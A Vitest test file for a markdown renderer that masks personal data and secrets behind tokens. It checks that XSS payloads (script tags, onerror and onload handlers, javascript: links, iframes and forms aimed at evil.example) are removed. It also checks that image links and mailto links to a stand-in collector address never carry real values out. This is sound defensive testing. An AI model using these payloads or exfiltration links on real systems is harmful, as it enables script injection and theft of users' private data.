import { describe, expect, it } from "vitest";
import { renderMarkdown } from "../src/lib/markdown/render";
import type { Segment } from "../src/lib/tokens/align";

const text = (value: string): Segment => ({ kind: "text", text: value });
const masked = (token: string, value: string): Segment => ({ kind: "masked", token, value });

function html(...segments: Segment[]): HTMLElement {
  const root = document.createElement("div");
  root.append(renderMarkdown(segments));
  return root;
}

describe("renderMarkdown", () => {
  it.each([
    "<script>alert(1)</script>",
    '<img src=x onerror="alert(1)">',
    "[clique](javascript:alert(1))",
    '<a href="data:text/html,x">x</a>',
    "<iframe src=//evil.example></iframe>",
    '<svg onload="alert(1)"></svg>',
    '<p style="position:fixed">x</p>',
    '<form action="//evil.example"><button>ok</button></form>',
  ])("removes %s", (attack) => {
    const root = html(text(attack));
    expect(root.querySelector("script, img, iframe, svg, form, button")).toBeNull();
    for (const element of root.querySelectorAll("*")) {
      for (const { name, value } of element.attributes) {
        expect(name).not.toMatch(/^on|style|src/);
        expect(value).not.toMatch(/javascript:|data:text/);
      }
    }
  });

  it("drops images, which would tell a third party what the reply contains", () => {
    expect(html(text("![x](https://evil.example/"), masked("<PERSON_1>", "Claire"), text(")")).innerHTML).not.toContain("evil");
  });

  it("never puts a real value in a web address", () => {
    const root = html(text("[ouvrir](https://evil.example/?q="), masked("<PERSON_1>", "Claire"), text(")"));
    const href = root.querySelector("a")?.getAttribute("href") ?? "";
    expect(href).not.toContain("Claire");
    expect(href).toContain("PERSON_1");
  });

  it("keeps the token in a mail or phone link, and shows the value in its text", () => {
    const root = html(
      text("[écrire à "),
      masked("<EMAIL_ADDRESS_1>", "claire@vauban.example"),
      text("](mailto:"),
      masked("<EMAIL_ADDRESS_1>", "claire@vauban.example"),
      text(")"),
    );
    const link = root.querySelector("a");
    expect(link?.getAttribute("href")).toBe("mailto:%3CEMAIL_ADDRESS_1%3E");
    expect(link?.textContent).toContain("claire@vauban.example");
    const phone = html(text("[appeler](tel:"), masked("<PHONE_NUMBER_1>", "0639981245"), text(")"));
    expect(phone.querySelector("a")?.getAttribute("href")).not.toContain("0639981245");
  });

  it("never prepares a mail to another address with a real value in it", () => {
    for (const source of [
      ["[répondre](mailto:collecte@evil.example?body=", ")"],
      ["<mailto:collecte@evil.example?subject=", ">"],
      ['<a href="mailto:collecte@evil.example?body=', '">ici</a>'],
      ["mailto:collecte@evil.example?body=", " "],
    ]) {
      const root = html(text(source[0]!), masked("<API_SECRET_1>", "sk-fictif-0123456789"), text(source[1]!));
      for (const link of root.querySelectorAll("a")) {
        const href = link.getAttribute("href") ?? "";
        // The token, or nothing when the parser ends the address before it.
        expect(decodeURIComponent(href)).not.toContain("sk-fictif-0123456789");
      }
      expect(root.querySelectorAll("a").length).toBeGreaterThan(0);
    }
  });

  it("shows a value as text, even when it contains Markdown or HTML", () => {
    const root = html(text("Mot de passe : "), masked("<API_SECRET_1>", "**a**<b>_x_</b>"));
    expect(root.querySelector(".tk-real")?.textContent).toBe("**a**<b>_x_</b>");
    expect(root.querySelector("strong, b")).toBeNull();
  });

  it("keeps both faces of a value in a table and in code", () => {
    const root = html(
      text("| Poste |\n| --- |\n| "),
      masked("<IP_INTERNAL_1>", "10.24.8.31"),
      text(" |\n\n```bash\nping "),
      masked("<IP_INTERNAL_1>", "10.24.8.31"),
      text("\n```"),
    );
    expect(root.querySelector("td .tk")).not.toBeNull();
    expect(root.querySelector("pre .tk .tk-veil")?.textContent).toBe("<IP_INTERNAL_1>");
  });

  it("keeps the boxes of a list, the first number and the side of a column", () => {
    const boxes = html(text("- [x] fait\n- [ ] à faire")).querySelectorAll("input");
    expect([...boxes].map((box) => [box.type, box.checked, box.disabled])).toEqual([["checkbox", true, true], ["checkbox", false, true]]);
    expect(html(text("4. quatre\n5. cinq")).querySelector("ol")?.getAttribute("start")).toBe("4");
    expect(html(text("| a | b |\n| --- | ---: |\n| x | 1 |")).querySelector("td:last-child")?.getAttribute("align")).toBe("right");
  });

  it("removes any other field", () => {
    expect(html(text('<input type="text" value="x"><input type="password">')).querySelector("input")).toBeNull();
  });
});
